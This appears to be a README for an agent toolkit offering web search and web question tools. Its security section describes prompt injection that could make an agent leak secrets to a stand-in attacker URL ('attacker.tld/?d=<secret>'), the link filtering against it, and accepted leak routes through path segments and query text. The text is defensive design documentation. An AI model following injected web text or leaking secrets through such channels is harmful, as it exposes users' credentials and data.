# @polvo/web-tools

The two web tools every agent has, served through the tool proxy like any app tool:

- `search_web`: Tavily search. Titles, links (http(s) only), short snippets and dates.
- `ask_web`: a question answered from the live web by Perplexity Sonar Pro, through OpenRouter, with the sources it cites.

Both are `read` tools (no approval) and their output reaches the model as untrusted content. Keys come from a saved key for the provider's host that the calling agent may use (one granted to it that its run may use, so a helper only what its lead may use too; else a space-wide one granted to no agent), else the env (`POLVO_TAVILY_API_KEY`, `POLVO_OPENROUTER_API_KEY`), and only ever go in an Authorization header; provider requests never follow redirects.

## Security

`ask_web` refuses a question whose links carry a query string, a fragment, a `user:password@` part or a non-http(s) scheme, so injected text cannot make Sonar fetch `https://attacker.tld/?d=<secret>`. Plain addresses (scheme, host, path) are allowed.

Accepted risk: data can still leave through path segments, or through the question or query text itself, which Perplexity and Tavily receive. The tools are read-only, and the owner accepted web tools that are always on.
